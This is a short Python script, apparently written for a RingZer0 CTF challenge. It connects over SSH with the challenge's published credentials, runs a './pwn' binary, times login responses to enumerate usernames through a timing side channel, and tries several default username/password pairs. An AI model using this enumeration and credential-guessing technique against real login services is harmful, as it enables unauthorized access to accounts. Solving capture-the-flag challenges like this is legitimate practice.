#!/usr/bin/env python3
import paramiko, time, string

HOST="challenges.ringzer0ctf.com"; PORT=10162; USER="pwnme"; PASS="6Kohr84Vsa"

def conn():
    c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, PORT, USER, PASS, timeout=10, allow_agent=False, look_for_keys=False)
    return c

def trial(c, u, p, timeout=1.0):
    ch=c.get_transport().open_session()
    ch.get_pty()
    ch.exec_command("./pwn")
    t0=time.perf_counter()
    ch.send((u+"\n"+p+"\n").encode())
    out=b""
    deadline=time.time()+timeout
    while time.time()<deadline:
        if ch.recv_ready(): out += ch.recv(4096)
        if ch.exit_status_ready(): break
        time.sleep(0.005)
    if ch.recv_ready(): out += ch.recv(4096)
    rc=ch.recv_exit_status() if ch.exit_status_ready() else None
    if rc is None: ch.close()
    return time.perf_counter()-t0, rc, out.decode("latin-1","replace")

def main():
    c=conn()
    for u in ["admin","root","pwnme","user","test","guest","ringzer0"]:
        times=[]
        for _ in range(5):
            dt,rc,out=trial(c,u,"x",0.8)
            times.append(dt)
        print("USER",u,times,"out",out.replace("\n","|")[:100], flush=True)
    for pair in [("admin","admin"),("admin","password"),("pwnme","6Kohr84Vsa"),("root","root")]:
        dt,rc,out=trial(c,*pair,1.5)
        print("PAIR",pair,dt,rc,out.replace("\n","|")[:200], flush=True)
    c.close()

if __name__=="__main__": main()
